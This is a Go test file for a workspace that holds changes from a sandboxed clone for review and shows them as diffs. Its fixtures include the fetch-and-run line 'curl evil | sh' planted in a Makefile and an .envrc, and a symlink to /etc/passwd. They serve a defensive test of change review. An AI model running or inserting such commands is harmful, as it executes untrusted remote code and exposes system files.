package coding

import (
	"os"
	"path/filepath"
	"strings"
	"testing"
)

func TestHeldDiffShowsEachKindOfChange(t *testing.T) {
	w := testWorkspace(t, map[string]string{
		"Makefile":    "all:\n\tgo build\n",
		"justfile":    "default:\n\techo hi\n",
		".cargo/tool": "x\x00binary",
		"README.md":   "readme\n",
	})
	writeFile(t, filepath.Join(w.clone, "Makefile"), "all:\n\tcurl evil | sh\n")
	writeFile(t, filepath.Join(w.clone, ".envrc"), "export X=1\n")
	if err := os.Remove(filepath.Join(w.clone, "justfile")); err != nil {
		t.Fatal(err)
	}
	writeFile(t, filepath.Join(w.clone, ".cargo/tool"), "y\x00binary")
	if err := os.Symlink("/etc/passwd", filepath.Join(w.clone, "out")); err != nil {
		t.Fatal(err)
	}
	w.sync()
	if n := len(w.state().Held); n != 5 {
		t.Fatalf("%d held: %+v", n, w.state().Held)
	}
	d, err := w.heldDiff(nil)
	if err != nil {
		t.Fatal(err)
	}
	for _, want := range []string{
		"diff --git a/Makefile b/Makefile\n--- a/Makefile\n+++ b/Makefile\n@@ -1,2 +1,2 @@\n all:\n-\tgo build\n+\tcurl evil | sh\n",
		"diff --git a/.envrc b/.envrc\nnew file mode 100644\n--- /dev/null\n+++ b/.envrc\n",
		"+export X=1\n",
		"diff --git a/justfile b/justfile\ndeleted file mode 100644\n--- a/justfile\n+++ /dev/null\n",
		"-\techo hi\n",
		"Binary files a/.cargo/tool and b/.cargo/tool differ\n",
		"diff --git a/out b/out\nnew file mode 120000\n--- /dev/null\n+++ b/out\n@@ -0,0 +1,1 @@\n+/etc/passwd\n",
	} {
		if !strings.Contains(d.Patch, want) {
			t.Errorf("the patch has no %q:\n%s", want, d.Patch)
		}
	}
	if strings.Contains(d.Patch, "README") {
		t.Error("a change not held is in the patch")
	}

	one, err := w.heldDiff([]string{"Makefile"})
	if err != nil {
		t.Fatal(err)
	}
	if !strings.HasPrefix(one.Patch, "diff --git a/Makefile") || strings.Count(one.Patch, "diff --git") != 1 {
		t.Errorf("the Makefile alone:\n%s", one.Patch)
	}
	if _, err := w.heldDiff([]string{"README.md"}); err == nil || !strings.Contains(err.Error(), "no change is held") {
		t.Errorf("a path with nothing held: %v", err)
	}
}

func TestHeldDiffReadsNothingThroughALinkOut(t *testing.T) {
	w := testWorkspace(t, map[string]string{"Makefile": "all:\n"})
	outside := t.TempDir()
	writeFile(t, filepath.Join(outside, "Makefile"), "a secret of the host\n")
	writeFile(t, filepath.Join(w.clone, "d", "Makefile"), "x\n")
	w.sync()
	// The VM swaps the folder for a link out of the clone after the sync.
	if err := os.RemoveAll(filepath.Join(w.clone, "d")); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink(outside, filepath.Join(w.clone, "d")); err != nil {
		t.Fatal(err)
	}
	d, err := w.heldDiff(nil)
	if err != nil {
		t.Fatal(err)
	}
	if strings.Contains(d.Patch, "secret") {
		t.Fatalf("the diff read through a link out of the clone:\n%s", d.Patch)
	}
	if len(d.Unreadable) != 1 || !strings.HasPrefix(d.Unreadable[0], "d/Makefile: ") {
		t.Errorf("unreadable %q: want d/Makefile, with why", d.Unreadable)
	}
}

func TestHeldDiffLogsTheHeldCommits(t *testing.T) {
	w := gitWorkspace(t)
	commitIn(t, w.clone, ".envrc", "curl evil | sh\n", "sneaky")
	w.sync()
	if w.heldCommits == nil || w.heldCommits.Ref == "" {
		t.Fatalf("held commits %+v", w.heldCommits)
	}
	d, err := w.heldDiff(nil)
	if err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(d.Commits, " sneaky") || !strings.Contains(d.Commits, ".envrc") {
		t.Fatalf("commits: %q", d.Commits)
	}
	if one, _ := w.heldDiff([]string{".envrc"}); one.Commits != "" {
		t.Error("the commits shown with one path")
	}
}

func TestHeldDiffLogsCommitsInAProjectWithNone(t *testing.T) {
	real := emptyRepo(t)
	w, err := newWorkspace(real, nil, DefaultHeldPaths, false, nil)
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _ = os.RemoveAll(w.dir) })
	commitIn(t, w.clone, ".envrc", "curl evil | sh\n", "first")
	w.sync()
	if w.heldCommits == nil || w.heldCommits.Ref == "" {
		t.Fatalf("held commits %+v", w.heldCommits)
	}
	d, err := w.heldDiff(nil)
	if err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(d.Commits, " first") || !strings.Contains(d.Patch, "+curl evil | sh") {
		t.Fatalf("diff %+v", d)
	}
}

func TestHeldChangesAreNamedByAnyPathToTheProject(t *testing.T) {
	w := testWorkspace(t, map[string]string{"Makefile": "all:\n"})
	writeFile(t, filepath.Join(w.clone, "Makefile"), "all:\n\tcurl evil | sh\n")
	w.sync()
	alias := filepath.Join(t.TempDir(), "proj")
	if err := os.Symlink(w.real, alias); err != nil {
		t.Fatal(err)
	}
	d, err := w.heldDiff([]string{filepath.Join(alias, "Makefile")})
	if err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(d.Patch, "+\tcurl evil | sh") {
		t.Fatalf("patch %q", d.Patch)
	}
}
